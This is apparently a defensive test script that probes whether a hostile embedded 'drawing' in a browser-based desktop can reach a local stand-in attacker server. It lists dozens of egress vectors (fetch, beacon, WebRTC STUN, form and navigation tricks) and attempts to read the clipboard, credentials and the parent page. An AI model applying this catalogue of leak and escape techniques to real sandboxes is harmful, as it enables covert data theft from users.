// What a hostile drawing can send out, in the browser BROWSER. A server on 8099 stands for the attacker's.
const L=require('../desktop/tests/lib.cjs'),http=require('http'),dgram=require('dgram'),fs=require('fs');(async()=>{
const hits=[];http.createServer((q,r)=>{hits.push(q.url);r.writeHead(200,{'access-control-allow-origin':'*','content-type':'text/html'});r.end('<p>outside');}).listen(8099,'127.0.0.1');
const udp=dgram.createSocket('udp4');udp.on('message',()=>hits.push('/udp'));udp.bind(8098,'127.0.0.1');
const d=L.dir+'/frame-'+(process.env.BROWSER??'chromium');fs.rmSync(d,{recursive:true,force:true});const t=await L.open(d),{p}=t;await t.idle();
await p.evaluate(()=>tab.kernel.write('secret.txt',new TextEncoder().encode('mine')));
const O='http://127.0.0.1:8099/';
const RTC=`const c=new R({iceServers:[{urls:'stun:127.0.0.1:8098'}]});c.createDataChannel('x');c.createOffer().then(o=>c.setLocalDescription(o));`;
const W={
 fetch:`cosmicless=1;await fetch('${O}fetch')`,xhr:`const x=new XMLHttpRequest();x.open('GET','${O}xhr');x.send()`,beacon:`navigator.sendBeacon('${O}beacon','x')`,
 ws:`new WebSocket('ws://127.0.0.1:8099/ws')`,es:`new EventSource('${O}es')`,img:`new Image().src='${O}img'`,
 imgset:`const i=document.createElement('img');i.srcset='${O}imgset 1x';document.body.append(i)`,
 cssimg:`document.body.style.backgroundImage='url(${O}cssimg)'`,cssimport:`const s=document.createElement('style');s.textContent='@import url(${O}cssimport);';document.head.append(s)`,
 font:`const f=new FontFace('q','url(${O}font)');f.load()`,script:`const s=document.createElement('script');s.src='${O}script';document.head.append(s)`,module:`import('${O}module')`,
 prefetch:`for(const r of ['prefetch','preload','modulepreload','prerender','stylesheet','icon','manifest','preconnect']){const l=document.createElement('link');l.rel=r;l.as='image';l.href='${O}link-'+r;document.head.append(l)}`,
 spec:`const s=document.createElement('script');s.type='speculationrules';s.textContent='{"prefetch":[{"source":"list","urls":["${O}spec"]}]}';document.head.append(s)`,
 iframe:`const f=document.createElement('iframe');f.src='${O}iframe';document.body.append(f)`,srcdoc:`const f=document.createElement('iframe');f.srcdoc='<img src="${O}srcdoc">';document.body.append(f)`,
 object:`const f=document.createElement('object');f.data='${O}object';document.body.append(f)`,
 worker:`new Worker(URL.createObjectURL(new Blob(["fetch('${O}worker');importScripts('${O}workerimport')"])))`,
 popup:`window.open('${O}popup')`,anchor:`const a=document.createElement('a');a.href='${O}anchor';a.target='_blank';a.ping='${O}ping';document.body.append(a);a.click()`,
 media:`const v=document.createElement('video');v.src='${O}media';v.poster='${O}poster';document.body.append(v)`,svg:`document.body.insertAdjacentHTML('beforeend','<svg><image href="${O}svg"/><use href="${O}use#a"/></svg>')`,
 rtc:`const R=self.RTCPeerConnection??self.webkitRTCPeerConnection;if(!R)throw new Error('gone');${RTC}`,
 rtcframe:`for(let i=0;i<60;i++){const f=document.createElement('iframe');f.srcdoc='x';document.body.append(f);const R=f.contentWindow?.RTCPeerConnection;if(R){${RTC}got.push('rtc of a frame');break}}`,
 rtcsync:`const D=document.createElement('div');D.innerHTML='<iframe srcdoc="<script>const R=self.RTCPeerConnection;parent.postMessage(typeof R,String.fromCharCode(42));${RTC.replace(/'/g,'&#39;')}<\\/script>"></iframe>';document.body.append(D)`,
 toploc:`top.location='${O}toploc'`,parentloc:`parent.location.href='${O}parentloc'`,
 topread:`got.push('READ '+parent.document.title)`,opfs:`const r=await navigator.storage.getDirectory();for await(const k of r.keys())got.push('OPFS '+k)`,idb:`const r=await new Promise((a,b)=>{const q=indexedDB.open('x');q.onsuccess=()=>a('IDB');q.onerror=()=>b(q.error)});got.push(r)`,
 cache:`got.push('CACHE '+(await caches.keys()).length)`,sw:`await navigator.serviceWorker.register('/sw.js');got.push('SW')`,bc:`const b=new BroadcastChannel('x');b.postMessage(1)`,
 clip:`got.push('CLIP '+await navigator.clipboard.readText())`,cred:`got.push('CRED '+await navigator.credentials.get({publicKey:{challenge:new Uint8Array(32)}}))`,
 full:`await document.documentElement.requestFullscreen();got.push('FULL')`,
};
const last={refresh:`document.head.insertAdjacentHTML('beforeend','<meta http-equiv=refresh content="0;url=${O}refresh">')`,form:`const f=document.createElement('form');f.action='${O}form';document.body.append(f);f.submit()`,formtop:`const f=document.createElement('form');f.action='${O}formtop';f.target='_top';document.body.append(f);f.submit()`,
selfloc:`location.href='${O}selfloc'`,selfreplace:`location.replace('${O}selfreplace')`,blobloc:`location.href=URL.createObjectURL(new Blob(['<img src="${O}blobimg"><script>fetch("${O}blobfetch")<\\/script>'],{type:'text/html'}))`,dataloc:`location.href='data:text/html,<img src="${O}dataimg"><script>fetch("${O}datafetch")<\\/script>'`,selfown:`location.href='/index.html'`};
const page=js=>`<body><script>self.got=[];(async()=>{${Object.entries(js).map(([k,v])=>`try{await Promise.race([(async()=>{${v}})(),new Promise((_,no)=>setTimeout(()=>no(new Error('no answer')),700))])}catch(e){got.push('${k}: '+String(e.name)+' '+String(e.message).slice(0,60))}`).join('\n')}
document.body.append(Object.assign(document.createElement('pre'),{id:'got',textContent:got.join('\\n')}));})()<\/script>`;
const show=async(title,js,ms)=>{hits.length=0;await p.evaluate(([t,h])=>tab.desk.draw(null,t,h,null,false),[title,page(js)]).catch(e=>console.log('draw',e.message.slice(0,200)));await p.waitForTimeout(ms);
 for(const f of p.frames().slice(-1))try{const g=f.locator('#got');if(await g.count())console.log(title,'said:\n  '+(await g.innerText()).replace(/\n/g,'\n  '));}catch{}
 console.log(title,'HITS',JSON.stringify([...new Set(hits)]),'top',p.url(),'pages',t.ctx.pages().length);};
const {RTCPeerConnection:_}=globalThis;await fetch(O+'control');{const s=dgram.createSocket('udp4');s.send('x',8098,'127.0.0.1',()=>s.close());}await p.waitForTimeout(300);console.log('control',JSON.stringify(hits));
hits.length=0;const plain=await t.ctx.newPage();await plain.goto('http://localhost:8090/icon-192.png');await plain.evaluate(js=>{const R=RTCPeerConnection;eval(js)},RTC).catch(e=>console.log('plain',e.message));await plain.waitForTimeout(2500);console.log('WebRTC of a plain page sends:',JSON.stringify([...new Set(hits)]));await plain.close();
await show('all',W,12000);
for(const [k,v] of Object.entries(last))await show(k,{[k]:v},2500);
await p.evaluate(()=>document.title).then(x=>console.log('desktop alive',x));
await t.ctx.close();process.exit(0);})().catch(e=>{console.log('ERR',e);process.exit(1)});
